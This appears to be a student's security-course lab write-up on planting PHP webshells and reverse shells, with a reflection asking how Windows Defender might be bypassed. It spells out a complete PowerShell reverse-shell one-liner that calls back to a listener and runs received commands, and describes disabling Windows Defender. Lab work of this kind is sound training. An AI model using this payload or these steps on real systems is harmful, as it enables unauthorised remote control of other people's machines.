## Creating a script that can open a webshell on a target machine

First step is making sure you have uploaded a webshell php file to your target machine or this wont work. Once this is done create a script that looks like this 

![image](https://github.com/antsap01/SEC-335/assets/113813026/edcebf7f-0a6f-4647-8cfb-9944673ff3cd)

Upload this script to your target machine. After this is done establish a listening port by running this command: 

![image](https://github.com/antsap01/SEC-335/assets/113813026/ad71888a-2efb-4f83-975e-aaec7609f5af)

Run the script remotly by using curl: 

![image](https://github.com/antsap01/SEC-335/assets/113813026/505103d0-3729-4af9-bd14-1f5bd059d9f2)

Once this is done, you should see this on your listening port (command above shows how to upload files to target machine

![image](https://github.com/antsap01/SEC-335/assets/113813026/7b21f259-f473-4bce-99b9-b5c78f7b2f32)

## Doing the same thing but on windows defender. 

To do this we need to first disable windows defender, you can do this by running this command: 

![image](https://github.com/antsap01/SEC-335/assets/113813026/1710a755-8c1e-4afb-a3f2-a3ca04f36dfd)

once this is done, run this command in an elevated cmd window (before running this make sure you have a listening port opened on the kali box) 

`>powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.123',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`

if this was run correctly you should see this on your kali box:

![image](https://github.com/antsap01/SEC-335/assets/113813026/cfaeda91-c01e-436d-9329-6ee50cebebc6)

## Working with the reverse shell php file.

Like the other webshell file, upload this to any target machine you wish. However; you have to make a few changes to the reverse php file first. Make this change in the file: The change is making sure the IP address is the same as the IP address of your listening host as well as the port you are using to listen on 

![image](https://github.com/antsap01/SEC-335/assets/113813026/2d034d27-f860-4c44-949c-81b029715e22)

upload this to a target machine and then open a listening port on the port you chose (4449)

once a listening port is open, open a browser and type the following: 

![image](https://github.com/antsap01/SEC-335/assets/113813026/c79ed8bd-e00e-4889-b933-76b8fb73bfc4)

If everything worked correctly you should see this back on your listening port: 

![image](https://github.com/antsap01/SEC-335/assets/113813026/7947f068-1bc6-4a50-a8f0-9f84f5b91e2f)


Reflection: 

This lab was a nice lab and it helped me a lot on understanding how someone can open a backdoor to a target machine using a php webshell script. This lab was straight forward but one question I do have is can you do the same webshell on windows without disabling windows defender. Like are there work arounds so that a hacker could execute the command that allowed them to access windows via a backdoor? 


